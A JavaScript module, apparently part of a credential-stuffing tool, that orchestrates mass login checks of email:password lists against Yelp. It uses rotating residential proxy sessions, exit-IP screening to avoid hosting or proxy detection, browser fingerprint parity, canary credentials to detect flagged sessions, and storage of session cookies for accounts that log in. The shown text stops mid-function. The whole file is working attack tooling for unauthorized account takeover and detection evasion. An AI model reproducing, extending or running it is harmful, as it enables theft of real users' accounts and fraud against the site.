'use strict';
// Fast precheck orchestration: warm-Chrome workers ported from the
// yelp-credential-validation runner, one sticky GeoNode session per chunk,
// tiny exit qualification probe, body-aware link classification, session burn
// gates + requeue, durable SQLite ledger, minimal-proxy artifacts.

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { spawn, spawnSync } = require('child_process');
const { now, sleep } = require('../core/util');
const { AppError, CODES } = require('../core/errors');
const proxiesApi = require('../state/proxiesApi');

const GEO_HOST = 'us.proxy.geonode.io';
const GEO_PORT = 10000;
const SOCKS_HOST = 'global.socksnode.com';
const SOCKS_PORT = 10000;
const DEFINITIVE = new Set(['valid', 'invalid', 'closed']);
const VERDICT_KEYS = ['valid', 'invalid', 'closed', 'link', 'link_device', 'link_delivery', 'unable', 'error', 'unknown'];
const IPV4_RE = /^\d{1,3}(?:\.\d{1,3}){3}$/;

function maskEmail(e) {
  const s = String(e || '');
  const at = s.indexOf('@');
  return at > 0 ? `${s[0]}***@${s.slice(at + 1)}` : '***';
}

function readGeoNode(cfg) {
  const file = path.join(cfg.dataDir, 'geonode.json');
  let g;
  try { g = JSON.parse(fs.readFileSync(file, 'utf8')); } catch (e) {
    throw new AppError(CODES.CONFIG_ERROR, `geonode credentials unreadable: ${file}`, {
      hint: 'Save {"host":"us.proxy.geonode.io","port":10000,"username":"...","password":"..."} (gitignored).',
    });
  }
  if (!g.username || !g.password) {
    throw new AppError(CODES.CONFIG_ERROR, 'geonode username/password missing', { hint: 'Fill agent/data/geonode.json.' });
  }
  return g;
}

function makeSession(provider) {
  const rnd = crypto.randomBytes(4).toString('hex');
  if (provider && provider.type === 'socksnode') {
    const rawUser = String(provider.username || '');
    const user = /-session-[A-Za-z0-9]{4,}/i.test(rawUser)
      ? rawUser.replace(/-session-[A-Za-z0-9]{4,}/i, () => `-session-${rnd}`)
      : rawUser;
    return {
      host: provider.host || SOCKS_HOST,
      port: Number(provider.port || SOCKS_PORT),
      user,
      pass: provider.password,
      ref: `socksnode:${Number(provider.port || SOCKS_PORT)}:${rnd}`,
    };
  }
  const user = `${provider.username}-country-us-session-${rnd}-lifetime-30`;
  return {
    host: GEO_HOST,
    port: GEO_PORT,
    user,
    pass: provider.password,
    ref: `geonode-us:10000:${rnd}`,
  };
}

// SocksNode is the clean pool after top-up: generate one sticky template and
// rotate its -session-<token> per exit (new IP each job, same account/password).
async function readSocksNode(cfg) {
  const key = proxiesApi.readKey(cfg);
  if (!key) {
    throw new AppError(CODES.CONFIG_ERROR, 'SocksNode API key is missing', {
      hint: 'Set SOCKSNODE_API_KEY or save {"apiKey":"sk_..."} to agent/data/socksnode.json',
    });
  }
  const baseUrl = cfg && cfg.socksnode && cfg.socksnode.baseUrl;
  const items = await proxiesApi.generate({
    apiKey: key, baseUrl, protocol: 'http', country: 'us', session: 'sticky',
    minutes: 60, count: 1, label: 'precheck', timeoutMs: 20000,
  });
  const item = Array.isArray(items) ? items.find(x => x && x.username && x.password) : null;
  if (!item) {
    throw new AppError(CODES.PROXY_EXHAUSTED, 'SocksNode API returned no proxy credentials', {
      hint: 'Check SocksNode balance with: node agent/bin/cli.js proxies --action status --json',
    });
  }
  return {
    type: 'socksnode',
    host: String(item.host || SOCKS_HOST),
    port: Number(item.port || SOCKS_PORT),
    username: String(item.username),
    password: String(item.password),
  };
}

async function resolveProvider(ctx, opts = {}) {
  const explicit = String(opts.provider || process.env.PRECHECK_PROVIDER || 'auto').toLowerCase();
  if (explicit === 'geonode') return { ...readGeoNode(ctx.cfg), type: 'geonode' };
  if (explicit === 'socksnode' || proxiesApi.readKey(ctx.cfg)) {
    try {
      return await readSocksNode(ctx.cfg);
    } catch (e) {
      if (explicit === 'socksnode') throw e;
      // auto mode: keep GeoNode as last resort when SocksNode is unavailable
      if (ctx.log && typeof ctx.log.warn === 'function') {
        ctx.log.warn('precheck_socksnode_fallback', { err: String(e && e.message || e).slice(0, 160) });
      }
    }
  }
  return { ...readGeoNode(ctx.cfg), type: 'geonode' };
}

// Tiny exit qualification probe (~300-1000 bytes vs ~1.3 MB full /login/ HTML).
// Rejects non-US, IPv6, hosting/proxy exits before any Chrome/page load.
function probeExit(geo, maxTries = 8, burnedSet = null) {
  let rejected = 0;
  let bytes = 0;
  const fields = 'status,message,query,countryCode,regionName,city,timezone,isp,as,mobile,proxy,hosting';
  for (let i = 0; i < maxTries; i++) {
    const s = makeSession(geo);
    const r = spawnSync('curl.exe', [
      '-sS', '--max-time', '8', '-x', `http://${s.host}:${s.port}`,
      '-U', `${s.user}:${s.pass}`, '-w', '\n%{size_download}',
      `http://ip-api.com/json/?fields=${fields}`,
    ], { encoding: 'utf8', timeout: 12000 });
    const out = String(r.stdout || '');
    const nl = out.lastIndexOf('\n');
    const body = nl >= 0 ? out.slice(0, nl) : out;
    const sz = nl >= 0 ? Number(out.slice(nl + 1).trim()) : 0;
    if (Number.isFinite(sz)) bytes += sz;
    let j = null;
    try { j = JSON.parse(body); } catch (e) { j = null; }
    const ok = !!(j && j.status === 'success'
      && IPV4_RE.test(String(j.query || ''))
      && String(j.countryCode || '').toUpperCase() === 'US'
      && j.timezone && /^(America|Pacific\/Honolulu)\//.test(String(j.timezone))
      && j.hosting !== true && j.proxy !== true);
    if (ok) {
      const ipHash = crypto.createHash('sha1').update(String(j.query)).digest('hex').slice(0, 12);
      if (burnedSet && burnedSet.has(ipHash)) { rejected++; continue; }
      s.tz = String(j.timezone);
      s.exit = {
        ipHash,
        country: 'US', state: j.regionName || j.region || null, city: j.city || null,
        tz: s.tz, isp: j.isp || null, asn: j.as || null, mobile: !!j.mobile,
      };
      return { session: s, rejected, bytes };
    }
    rejected++;
  }
  return { session: null, rejected, bytes };
}

// Backwards-compatible name for callers/tests.
function probeSession(geo, maxTries = 8) {
  const r = probeExit(geo, maxTries);
  return r.session;
}

function parseSourceAccounts(file, { skipLines = 0, limit = 0 } = {}) {
  const abs = path.resolve(file);
  if (!fs.existsSync(abs)) throw new AppError(CODES.CONFIG_ERROR, `accounts file not found: ${file}`);
  const raw = fs.readFileSync(abs, 'utf8').replace(/^\uFEFF/, '').split(/\r?\n/);
  const start = Math.max(0, Number(skipLines) || 0);
  const seen = new Set();
  const rows = [];
  let dupInFile = 0;
  for (let i = start; i < raw.length; i++) {
    const line = raw[i].trim();
    if (!line || line.startsWith('#')) continue;
    const c = line.indexOf(':');
    if (c <= 0) continue;
    const email = line.slice(0, c).trim();
    const pass = line.slice(c + 1);
    if (!email || !pass || !email.includes('@')) continue;
    const key = email.toLowerCase();
    if (seen.has(key)) { dupInFile++; continue; }
    seen.add(key);
    rows.push({ email, key, pass, line: i + 1 });
    if (limit && rows.length >= limit) break;
  }
  return { rows, dupInFile, source: abs };
}

async function sheetEmails(cfg, log) {
  try {
    const ss = require('../ops/sheetSync');
    const conf = ss.loadSheetConfig(cfg);
    if (!conf.spreadsheetId) return new Set();
    const token = await ss.getAccessToken(conf);
    const tab = String(conf.tab || 'Tài khoản');
    const r = await fetch(`https://sheets.googleapis.com/v4/spreadsheets/${conf.spreadsheetId}/values/${encodeURIComponent(tab)}!A1:A`, { headers: { authorization: `Bearer ${token}` } });
    if (!r.ok) throw new Error(`HTTP ${r.status}`);
    const j = await r.json();
    const out = new Set();
    for (const v of (j.values || []).slice(1)) {
      const e = String((v && v[0]) || '').trim().toLowerCase();
      if (e) out.add(e);
    }
    return out;
  } catch (e) {
    if (log && typeof log.warn === 'function') log.warn('precheck_sheet_dedupe_failed', { err: String(e && e.message || e).slice(0, 120) });
    return new Set();
  }
}

function loadDedupe(ctx) {
  const db = new Map();
  const ledger = new Set();
  try {
    for (const r of ctx.bridge.db.prepare('SELECT email, state, link_attempts FROM accounts').all()) {
      db.set(String(r.email).trim().toLowerCase(), { state: String(r.state || ''), linkAttempts: Number(r.link_attempts || 0) });
    }
  } catch (e) { /* empty DB */ }
  try {
    for (const r of ctx.bridge.db.prepare("SELECT lower(email) email FROM precheck_results WHERE verdict IN ('valid','invalid','closed')").all()) {
      ledger.add(String(r.email).trim().toLowerCase());
    }
  } catch (e) { /* pre-v13 */ }
  return { db, ledger };
}

async function selectAccounts(ctx, opts = {}) {
  const parsed = parseSourceAccounts(opts.accounts, { skipLines: opts.skipLines || 0, limit: 0 });
  const limit = Math.max(0, Number(opts.limit || 0));
  const dedupe = { sheet: 0, db: 0, ledger: 0, internal: parsed.dupInFile };
  let sheetSet = new Set();
  const d = loadDedupe(ctx);
  if (!opts.noDedupe) sheetSet = await sheetEmails(ctx.cfg, ctx.log);
  const selected = [];
  for (const row of parsed.rows) {
    if (!opts.noDedupe) {
      if (sheetSet.has(row.key)) { dedupe.sheet++; continue; }
      const a = d.db.get(row.key);
      if (a && ((a.state && a.state !== 'new') || a.linkAttempts > 0)) { dedupe.db++; continue; }
      if (d.ledger.has(row.key)) { dedupe.ledger++; continue; }
    }
    selected.push(row);
    if (limit && selected.length >= limit) break;
  }
  return { selected, dedupe, totalSourceRows: parsed.rows.length, source: parsed.source };
}

function sanitizeVerdict(row) {
  let v = String(row && row.verdict || '').toLowerCase();
  if (!VERDICT_KEYS.includes(v)) {
    if (row && row.success) v = 'valid';
    else if (row && row.closed) v = 'closed';
    else if (row && row.validated) v = 'invalid';
    else if (row && row.link) v = (row.linkKind === 'delivery' ? 'link_delivery' : 'link_device');
    else if (row && row.unable) v = 'unable';
    else v = 'error';
  }
  if (v === 'valid' && !(row && row.success)) v = 'error';
  if (v === 'link') v = row && row.linkKind === 'delivery' ? 'link_delivery' : 'link_device';
  return v;
}

function readJsonLines(file) {
  const out = [];
  try {
    const txt = fs.readFileSync(file, 'utf8');
    for (const line of txt.split(/\r?\n/)) {
      if (!line.trim()) continue;
      try { out.push(JSON.parse(line)); } catch (e) { /* skip malformed */ }
    }
  } catch (e) { /* missing */ }
  return out;
}

// One persistent Chrome disk cache per worker slot under _local/precheck-cache/f<N>.
// It survives temp cleaners/reboots and lets the next run reuse Yelp HTML/JS/captcha
// assets from disk instead of paying proxy bytes again. When a new worker slot has no
// cache yet, seed it from an existing warm slot before spawning (best effort, sync so
// it happens before any worker starts).
function seedPrecheckCaches(cacheRoot, workers) {
  const out = { source: null, seeded: 0 };
  try {
    fs.mkdirSync(cacheRoot, { recursive: true });
    const dirs = [];
    const n = Math.max(1, Number(workers || 1));
    for (let i = 0; i < n; i++) {
      const d = path.join(cacheRoot, 'f' + i);
      let entries = 0;
      try { entries = fs.readdirSync(d).length; } catch (e) { /* not created yet */ }
      dirs.push({ d, entries });
    }
    const src = dirs.find(x => x.entries > 0);
    if (!src) return out;
    out.source = path.basename(src.d);
    for (const x of dirs) {
      if (x.entries > 0) continue;
      try {
        fs.mkdirSync(x.d, { recursive: true });
        fs.cpSync(src.d, x.d, { recursive: true, force: true });
        out.seeded++;
      } catch (e) { /* best effort; cold cache still works */ }
    }
  } catch (e) { /* best effort */ }
  return out;
}

/** @param {{ workerIdx: number, chunkFile: string, outFile: string, secretFile: string, session: any, chunkCount: number, timeoutMs?: number, cacheDir?: string, opts?: { reloadEvery?: number, pace?: number } }} p */
function runWorker({ workerIdx, chunkFile, outFile, secretFile, session, chunkCount, timeoutMs, cacheDir = '', opts = {}, canaryFirst = false }) {
  return new Promise(resolve => {
    let win = '900,700';
    try {
      // Keep the real Chrome window aligned with the spoofed outer/screen size.
      // windowSizeFor() picks 1366-1920 windows, which exceeds the parity screen
      // (1024x768) and becomes a window > screen risk signal.
      const fpDisabled = process.env.FP_PARITY === '0';
      const outer = !fpDisabled ? (process.env.FP_OUTER || '900x700') : '';
      const oo = outer ? outer.split('x').map(Number) : [];
      if (oo.length === 2 && oo.every(Number.isFinite) && oo[0] > 0 && oo[1] > 0) {
        win = `${oo[0]},${oo[1]}`;
      } else {
        const lf = require('../browser/loginfarm');
        const sz = lf.windowSizeFor ? lf.windowSizeFor(session.ref) : null;
        if (Array.isArray(sz) && sz.length >= 2) win = `${sz[0]},${sz[1]}`;
      }
    } catch (e) { /* keep default */ }
    const env = {
      ...process.env,
      BID: String(workerIdx),
      LIST: chunkFile,
      OUT: outFile,
      SECRET_OUT: secretFile,
      PU: session.user,
      PW: session.pass,
      PROXY_HOST: session.host,
      PROXY_PORT: String(session.port),
      BUDGET: String(Math.max(250, chunkCount)),
      RELOAD_EVERY: String(opts.reloadEvery != null ? opts.reloadEvery : 100),
      PACE: String(opts.pace != null ? opts.pace : 0),
      TZID: session.tz || process.env.PRE_TZID || 'America/Chicago',
      LOCALE: process.env.PRE_LOCALE || 'en-US',
      WIN_SIZE: win,
      GATE: '1',
      CANARY_FIRST: canaryFirst ? '1' : '0',
      CACHE_DIR: cacheDir || process.env.PRECHECK_CACHE_DIR || '',
    };
    const child = spawn(process.execPath, [path.join(__dirname, 'worker.js')], {
      cwd: path.resolve(__dirname, '..', '..', '..'),
      env,
      stdio: 'ignore',
      windowsHide: true,
    });
    let timedOut = false;
    const timer = setTimeout(() => {
      timedOut = true;
      try { require('../ops/hygiene').killProcessTree(child.pid); } catch (e) { try { child.kill(); } catch (x) {} }
    }, Math.max(30000, Number(timeoutMs || 1200000)));
    child.on('error', () => { clearTimeout(timer); resolve({ code: -1, timedOut }); });
    child.on('close', code => { clearTimeout(timer); resolve({ code: Number(code || 0), timedOut }); });
  });
}

async function runPrecheck(ctx, opts = {}) {
  const t0 = now();
  const workers = Math.max(1, Math.min(20, Number(opts.workers || 2)));
  const chunkSize = Math.max(1, Math.min(1000, Number(opts.chunk || 250)));
  const linkStopPct = opts.linkStopPct == null ? 0.15 : Number(opts.linkStopPct);
  const maxAttempts = Math.max(1, Number(opts.maxAttempts || 3));
  const MAX_SESSION_BURNS = Math.max(5, Number(opts.maxSessionBurns || 30));
  // A proven-clean sticky exit is scarce; reuse it for the next queued job while it
  // stays within the per-exit POST budget and its sticky lifetime.
  const MAX_SESSION_POSTS = Math.max(120, Number(opts.maxSessionPosts || 220));
  const MAX_SESSION_AGE_MS = Math.max(60000, Number(opts.maxSessionAgeMs || 20 * 60 * 1000));
  // Remember exits burned in the last 3 days so probeExit skips them before paying a
  // Chrome launch; backoff grows on consecutive burns. Chunk size/streams stay unchanged.
  const PROBE_TRIES = 16;
  const BURNED_TTL_MS = Math.max(3600000, Number(opts.burnedTtlMs || 3 * 24 * 3600 * 1000));
  const burnedExits = new Set();
  try {
    const burnRows = ctx.bridge.db.prepare("SELECT DISTINCT exit_ip_hash FROM precheck_sessions WHERE status='burned' AND exit_ip_hash IS NOT NULL AND updated_at >= ?").all(now() - BURNED_TTL_MS);
    for (const r of burnRows) burnedExits.add(String(r.exit_ip_hash));
  } catch (e) { /* ledger optional */ }
  const cleanPool = [];
  let cleanSessionsReused = 0;
  const takeCleanSession = (needed) => {
    while (cleanPool.length) {
      const s = cleanPool.pop();
      if (!s) continue;
      if ((s.usedPosts || 0) + Number(needed || 0) > MAX_SESSION_POSTS) continue;
      if (s.createdAt && (now() - s.createdAt) >= MAX_SESSION_AGE_MS) continue;
      return s;
    }
    return null;
  };
  const sel = await selectAccounts(ctx, opts);
  const emptyCounts = { valid: 0, invalid: 0, closed: 0, link: 0, unable: 0, error: 0 };
  const emptyRaw = {
    posted: 0, valid: 0, invalid: 0, closed: 0, linkDevice: 0, linkDelivery: 0,
    routeNoise: 0, tokfail: 0, r429: 0, r403: 0, r407: 0, bytes: 0, pageLoads: 0,
  };
  if (!sel.selected.length) {
    return {
      runId: null, dryRun: !!opts.dryRun, total: 0, selected: 0, skippedDedupe: sel.dedupe,
      counts: emptyCounts, raw: emptyRaw, definitive: 0, verdictComplete: false, rows: [], elapsedMs: now() - t0,
    };
  }
  if (opts.dryRun) {
    return {
      runId: null, dryRun: true, total: sel.selected.length, selected: sel.selected.length,
      skippedDedupe: sel.dedupe, counts: emptyCounts, raw: emptyRaw, definitive: 0, verdictComplete: false,
      rows: sel.selected.map(r => ({ line: r.line, email: opts.reveal ? r.email : maskEmail(r.email) })),
      elapsedMs: now() - t0,
    };
  }
  const provider = await resolveProvider(ctx, opts);
  // Reuse a persistent warm Chrome disk cache across runs too: cold Yelp login page was
  // ~1.7MB, warm cache ~90KB after static blocking. Default lives under _local/ (gitignored),
  // not OS temp, so temp cleaners / clean --auto cannot wipe it. PRECHECK_CACHE_DIR overrides.
  const cacheRoot = path.resolve(opts.cacheDir || process.env.PRECHECK_CACHE_DIR || path.join(ctx.root, '_local', 'precheck-cache'));
  const cacheSeed = seedPrecheckCaches(cacheRoot, workers);
  if (cacheSeed.source) {
    try { if (ctx.log && typeof ctx.log.info === 'function') ctx.log.info('precheck_cache_seed', { root: cacheRoot, source: cacheSeed.source, seeded: cacheSeed.seeded, workers }); } catch (e) { /* log optional */ }
  }
  // Synthetic canary: one throwaway wrong-password credential per run, prepended to
  // every chunk and never counted as a real row. Clean exits compare it and answer
  // "incorrect" (validated); burned exits answer link_device/unable. Using a synthetic
  // address avoids a real ledger account becoming 2FA-flagged after repeated probes
  // (which made old canary accounts return link_device on every fresh clean exit).
  const canary = {
    email: `precheck-probe-${crypto.randomBytes(6).toString('hex')}@example.invalid`,
    key: '',
    pass: `Px${crypto.randomBytes(9).toString('hex')}`,
    line: 0,
    isCanary: true,
    synthetic: true,
  };
  canary.key = canary.email.toLowerCase();
  const canaryId = canary.key;
  const runId = opts.runId ? String(opts.runId) : `pre-${new Date().toISOString().replace(/[-:.TZ]/g, '').slice(0, 14)}-${crypto.randomBytes(3).toString('hex')}`;
  const runDir = path.join(ctx.root, '_local', 'runs', runId);
  fs.mkdirSync(runDir, { recursive: true });
  const nowAt = now();
  // A killed/timed-out run leaves status='running' in the ledger; the run lock is
  // single-owner, so mark any stale running run stopped before starting this one.
  try {
    ctx.bridge.db.prepare("UPDATE precheck_runs SET status='stopped', updated_at=? WHERE status='running'").run(nowAt);
  } catch (e) { /* ledger best effort */ }
  const runConfig = {
    workers, chunkSize, linkStopPct, maxAttempts,
    provider: provider.type === 'socksnode' ? 'socksnode-us' : 'geonode-us',
    probe: 'ip-api', gate: 'canary+rolling',
  };
  ctx.bridge.db.prepare(`INSERT INTO precheck_runs(run_id,source,started_at,status,config_json,updated_at)
    VALUES(?,?,?,?,?,?)`).run(
    runId, path.basename(sel.source), nowAt, 'running', JSON.stringify(runConfig), nowAt,
  );

  const chunks = [];
  for (let i = 0; i < sel.selected.length; i += chunkSize) chunks.push(sel.selected.slice(i, i + chunkSize));
  const counts = { ...emptyCounts };
  const raw = { ...emptyRaw };
  const real = { valid: 0, invalid: 0, closed: 0, linkDevice: 0, linkDelivery: 0, unable: 0, unresolved: 0 };
  const canaryStats = { enabled: !!canary, checks: 0, rejected: 0, linkDevice: 0, other: 0 };
  const allRows = [];
  const chunkSummaries = [];
  const sessionLog = [];
  const probes = { rejected: 0, bytes: 0, used: 0 };
  let sessionBurns = 0;
  let consecutiveBurns = 0;
  let rowsRequeued = 0;
  let stopReason = null;
  let jobSeq = 0;

  const insertResult = ctx.bridge.db.prepare(`INSERT INTO precheck_results
    (run_id,email,verdict,code,attempts,proxy_ref,latency_ms,token_ms,post_ms,zss_present,cookie_json,cookie_saved_at,created_at,updated_at)
    VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?)
    ON CONFLICT(run_id,email) DO UPDATE SET
      verdict=excluded.verdict, code=excluded.code, attempts=excluded.attempts, proxy_ref=excluded.proxy_ref,
      latency_ms=excluded.latency_ms, token_ms=excluded.token_ms, post_ms=excluded.post_ms, zss_present=excluded.zss_present,
      cookie_json=COALESCE(excluded.cookie_json, precheck_results.cookie_json),
      cookie_saved_at=COALESCE(excluded.cookie_saved_at, precheck_results.cookie_saved_at), updated_at=excluded.updated_at`);
  const tx = (fn) => {
    try { ctx.bridge.db.exec('BEGIN IMMEDIATE'); fn(); ctx.bridge.db.exec('COMMIT'); }
    catch (e) { try { ctx.bridge.db.exec('ROLLBACK'); } catch (x) {} throw e; }
  };

  const finalByKey = new Map();
  const finalize = (row) => {
    if (finalByKey.has(row.key)) return;
    finalByKey.set(row.key, row);
    if (counts[row.verdict] != null) counts[row.verdict]++;
    try {
      const at = now();
      tx(() => {
        insertResult.run(
          runId, row.email, row.verdict, row.code, row.attempts || 1, row.proxyRef || null,
          row.latencyMs == null ? null : row.latencyMs, row.tokenMs == null ? null : row.tokenMs,
          row.postMs == null ? null : row.postMs, row.zssPresent ? 1 : 0,
          row.cookies ? JSON.stringify(row.cookies) : null, row.cookies ? at : null, at, at,
        );
        if ((row.verdict === 'invalid' || row.verdict === 'closed') && row.pass) {
          try { ctx.bridge.upsertAccount({ email: row.email, pass: row.pass, state: 'dead' }); } catch (e) { /* ledger truth */ }
        } else if (row.verdict === 'valid' && row.pass) {
          // Materialize the valid account right away so Sheet/enrich-fast have the
          // full row: password, profile URL (userid), and the precheck cookie session.
          try {
            const patch = { email: row.email, pass: row.pass, state: 'valid' };
            if (row.userId) patch.profileJson = { profileUrl: `https://www.yelp.com/user_details?userid=${encodeURIComponent(row.userId)}` };
            if (Array.isArray(row.cookies) && row.cookies.length) {
              patch.session = { cookies: row.cookies, ua: null, ip: null, savedAt: at };
              patch.cookieAt = at;
            }
            ctx.bridge.upsertAccount(patch);
          } catch (e) { /* ledger truth */ }
        }
      });
    } catch (e) { /* keep in memory; report still truthful */ }
    allRows.push({
      line: row.line, email: opts.reveal ? row.email : maskEmail(row.email),
      verdict: row.verdict, code: row.code,
      attempts: row.attempts || 1, latencyMs: row.latencyMs == null ? null : row.latencyMs,
      tokenMs: row.tokenMs == null ? null : row.tokenMs, postMs: row.postMs == null ? null : row.postMs,
      cookieSaved: !!row.cookies, proxyRef: row.proxyRef || null,
    });
  };

  const makeJob = (chunkIdx, pending, attempts, delivery, session, reuse, sessionStats) => ({
    jobId: ++jobSeq, chunkIdx, pending, attempts, delivery, session: session || null, reuse: !!reuse,
    sessionStats: sessionStats || null,
  });
  const jobs = chunks.map((c, i) => makeJob(i, c.slice(), new Map(), new Map(), null, false, null));

  let activeChunk = null;
  const handleResults = (results) => {
    for (const res of results) {
      const publicRows = readJsonLines(res.outFile);
      const secretRows = readJsonLines(res.secretFile);
      try { fs.rmSync(res.secretFile, { force: true }); } catch (e) {}
      const cookiesByEmail = new Map();
      const userIdByEmail = new Map();
      for (const s of secretRows) {
        if (s && s.email && Array.isArray(s.cookies)) cookiesByEmail.set(String(s.email).toLowerCase(), s.cookies);
        if (s && s.email && s.userId) userIdByEmail.set(String(s.email).toLowerCase(), String(s.userId));
      }
      try { fs.rmSync(res.chunkFile, { force: true }); } catch (e) {}
      const summary = publicRows.find(x => x && x.event === 'summary') || null;
      if (res.session) res.session.usedPosts = (res.session.usedPosts || 0) + (summary ? Number(summary.posted) || 0 : 0);
      const byEmail = new Map();
      for (const r of publicRows) {
        // Only actual credential records. Events such as row_unresolved also carry an
        // email field; letting them into byEmail overwrote the canary/real verdict with
        // 'error' and made burned sessions look clean.
        if (!r || r.event || !r.email || r.i == null) continue;
        byEmail.set(String(r.email).toLowerCase(), r);
      }
      const events = publicRows.filter(r => r && r.event);
      if (summary) {
        raw.posted += Number(summary.posted) || 0;
        raw.valid += Number(summary.success) || 0;
        raw.invalid += Number(summary.validated) || 0;
        raw.closed += Number(summary.closed) || 0;
        raw.linkDevice += Number(summary.linkDevice) || 0;
        raw.linkDelivery += Number(summary.linkDelivery) || 0;
        raw.routeNoise += Number(summary.routeNoise != null ? summary.routeNoise : summary.unresolved) || 0;
        raw.tokfail += Number(summary.tokFail) || 0;
        raw.r429 += Number(summary.r429) || 0;
        raw.r403 += Number(summary.r403) || 0;
        raw.r407 += Number(summary.r407) || 0;
        raw.bytes += Number(summary.bytes) || 0;
        raw.pageLoads += Number(summary.pageLoads) || 1;
      } else {
        raw.routeNoise += res.pending.length;
      }
      const blockedSummary = !!(summary && summary.blocked);
      const abandon = summary && summary.abandonReason ? summary.abandonReason : (blockedSummary ? 'blocked' : null);
      // Canary check: a known invalid credential must come back invalid on a
      // clean exit. Any device-link/unable/error means the session is burned;
      // discard it without charging the real pending rows.
      const canaryWr = canary ? byEmail.get(canaryId) : null;
      const canaryVerdict = canary ? (canaryWr ? sanitizeVerdict(canaryWr) : 'error') : null;
      // Only a real comparison on the known-invalid canary marks the session clean.
      // Anything else (link_device/link_delivery/unable/route-noise/error) rejects it
      // without charging the real pending rows.
      const CANARY_CLEAN_VERDICTS = new Set(['invalid', 'valid', 'closed']);
      const canaryBurned = !canary ? false : !CANARY_CLEAN_VERDICTS.has(canaryVerdict);
      const canaryClean = !canary || CANARY_CLEAN_VERDICTS.has(canaryVerdict);
      if (canary) {
        canaryStats.checks++;
        if (canaryBurned) {
          canaryStats.rejected++;
          if (canaryVerdict === 'link_device') canaryStats.linkDevice++; else canaryStats.other++;
        }
      }
      const sessionRef = res.session.ref;
      const ex = res.session.exit || {};
      const stSession = now();
      const insertSession = (status, reason) => {
        try {
          ctx.bridge.db.prepare(`INSERT INTO precheck_sessions
            (session_ref,run_id,exit_ip_hash,country,state,city,tz,isp,asn,ipv4,mobile,status,abandon_reason,
             posts,comparisons,link_device,link_delivery,route_noise,tokfail,bytes,page_loads,started_at,ended_at,updated_at)
            VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
            ON CONFLICT(session_ref) DO UPDATE SET
              status=excluded.status, abandon_reason=excluded.abandon_reason,
              posts=precheck_sessions.posts+excluded.posts,
              comparisons=precheck_sessions.comparisons+excluded.comparisons,
              link_device=precheck_sessions.link_device+excluded.link_device,
              link_delivery=precheck_sessions.link_delivery+excluded.link_delivery,
              route_noise=precheck_sessions.route_noise+excluded.route_noise,
              tokfail=precheck_sessions.tokfail+excluded.tokfail,
              bytes=precheck_sessions.bytes+excluded.bytes,
              page_loads=precheck_sessions.page_loads+excluded.page_loads,
              ended_at=excluded.ended_at, updated_at=excluded.updated_at`)
            .run(
              sessionRef, runId, ex.ipHash || null, ex.country || 'US', ex.state || null, ex.city || null,
              ex.tz || res.session.tz || null, ex.isp || null, ex.asn || null, 1, ex.mobile ? 1 : 0,
              status, reason || null,
              summary ? Number(summary.posted) || 0 : 0,
              summary ? (Number(summary.success) || 0) + (Number(summary.validated) || 0) + (Number(summary.closed) || 0) : 0,
              summary ? Number(summary.linkDevice) || 0 : 0,
              summary ? Number(summary.linkDelivery) || 0 : 0,
              summary ? Number(summary.routeNoise != null ? summary.routeNoise : summary.unresolved) || 0 : res.pending.length,
              summary ? Number(summary.tokFail) || 0 : 0,
              summary ? Number(summary.bytes) || 0 : 0,
              summary ? Number(summary.pageLoads) || 1 : 1,
              stSession, stSession, stSession,
            );
        } catch (e) { /* session ledger best effort */ }
      };
      if (!canaryClean) {
        if (canaryVerdict === 'link_device') sessionBurns++; else sessionBurns++;
        consecutiveBurns++;
        insertSession('burned', `canary:${canaryVerdict}`);
        if (res.session && res.session.exit && res.session.exit.ipHash) burnedExits.add(String(res.session.exit.ipHash));
        chunkSummaries.push({
          chunk: res.chunkIdx, job: res.jobId, exitCode: res.code, timedOut: res.timedOut,
          rows: res.pending.length, retryRows: res.pending.length, canaryVerdict,
          exit: ex, session: sessionRef,
          summary: summary ? {
            posted: summary.posted, comparisons: 0, linkDevice: summary.linkDevice || 0, linkDelivery: summary.linkDelivery || 0,
            routeNoise: summary.routeNoise != null ? summary.routeNoise : summary.unresolved,
            tokFail: summary.tokFail || 0, abandonReason: abandon || `canary:${canaryVerdict}`, blocked: true,
            bytes: summary.bytes || 0, mb: summary.mb || 0, bytesPerPost: summary.bytesPerPost || 0,
            avgTokMs: summary.avgTokMs || 0, avgPostMs: summary.avgPostMs || 0, avgMs: summary.avgMs || 0,
            secs: summary.secs || 0, reloads: summary.reloads || 0, pageLoads: 1,
          } : null,
        });
        sessionLog.push({
          session: sessionRef, job: res.jobId, exit: ex, usedNew: res.usedNew, reusedClean: !!res.reusedClean,
          blocked: true, abandonReason: `canary:${canaryVerdict}`,
          bytes: summary ? Number(summary.bytes) || 0 : 0,
        });
        // Same pending rows and unchanged attempt counters; next job takes a fresh exit.
        jobs.push(makeJob(res.chunkIdx, res.pending, new Map(res.attempts), new Map(res.delivery), null, false, null));
        continue;
      }
      if (blockedSummary) { sessionBurns++; consecutiveBurns++; } else { consecutiveBurns = 0; }
      if (blockedSummary && res.session && res.session.exit && res.session.exit.ipHash) burnedExits.add(String(res.session.exit.ipHash));
      const reuseSession = !blockedSummary && res.code === 0;
      const retryAttempted = [];
      const retryUntouched = [];
      const nextAttempts = new Map(res.attempts);
      const nextDelivery = new Map(res.delivery);
      // Which pending rows were actually attempted? Worker rows/events carry 1-based
      // index (`i`/`at`) with canary offset; everything past maxAt was never posted.
      let maxAt = 0;
      for (const wr of byEmail.values()) {
        if (wr && Number.isFinite(Number(wr.i))) maxAt = Math.max(maxAt, Number(wr.i));
        if (wr && wr.email && String(wr.email).toLowerCase() === canaryId && Number.isFinite(Number(wr.i))) maxAt = Math.max(maxAt, Number(wr.i));
      }
      for (const ev of events) if (ev && Number.isFinite(Number(ev.at))) maxAt = Math.max(maxAt, Number(ev.at));
      if (!summary) maxAt = res.pending.length + (canary ? 1 : 0);
      const attemptedCount = Math.max(0, maxAt - (canary ? 1 : 0));
      const retryByKey = new Map();
      const pushRetry = (cred, delayed) => {
        if (delayed) retryAttempted.push(cred);
        else if (!retryByKey.has(cred.key)) { retryByKey.set(cred.key, cred); }
      };
      for (let pi = 0; pi < res.pending.length; pi++) {
        const cred = res.pending[pi];
        const key = cred.key;
        const wr = byEmail.get(key);
        const attempted = !!wr || pi < attemptedCount || events.some(ev => ev && ev.email && String(ev.email).toLowerCase() === key);
        if (!attempted) {
          pushRetry({ ...cred, attempts: res.attempts.get(key) || 0 }, false);
          continue;
        }
        const prev = res.attempts.get(key) || 0;
        const attempt = prev + 1;
